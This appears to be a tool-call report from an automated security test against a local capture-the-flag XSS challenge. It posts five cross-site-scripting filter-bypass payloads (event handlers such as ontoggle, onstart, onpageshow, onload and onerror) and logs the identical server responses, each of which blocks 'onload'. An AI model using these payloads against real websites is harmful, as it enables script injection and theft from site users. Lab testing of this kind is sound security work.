# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: xss_waf_bypass_alternative_eve
- **Call ID**: 3EKxR3p8NYX73OOuMCs8Y7AytfW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32785
body: |-
    solution=<details open ontoggle=alert('XSS')>
    solution=<marquee onstart=alert('XSS')>
    solution=<body onpageshow=alert('XSS')>
    solution=<svg/onload=alert('XSS')>
    solution=<img src=x onerror=alert('XSS')>
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 2048
method: POST
paths: |-
    /xss25
    /xss25
    /xss25
    /xss25
    /xss25
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /xss25 -> Status: 200, Size: 827 bytes
[info] [1/5] /xss25 -> Status: 200, Size: 827 bytes
[info] [2/5] /xss25 -> Status: 200, Size: 827 bytes
[info] [4/5] /xss25 -> Status: 200, Size: 827 bytes
[info] [3/5] /xss25 -> Status: 200, Size: 827 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3604032791.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /xss25
Status: 200
Size: 827 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:04:10 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /xss25
Status: 200
Size: 827 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:04:10 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /xss25
Status: 200
Size: 827 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:04:10 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /xss25
Status: 200
Size: 827 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:04:10 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /xss25
Status: 200
Size: 827 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:04:10 GMT
Content-Length: 827


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /xss25                                             200      827       
[info] 1      /xss25                                             200      827       
[info] 2      /xss25                                             200      827       
[info] 4      /xss25                                             200      827       
[info] 3      /xss25                                             200      827       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
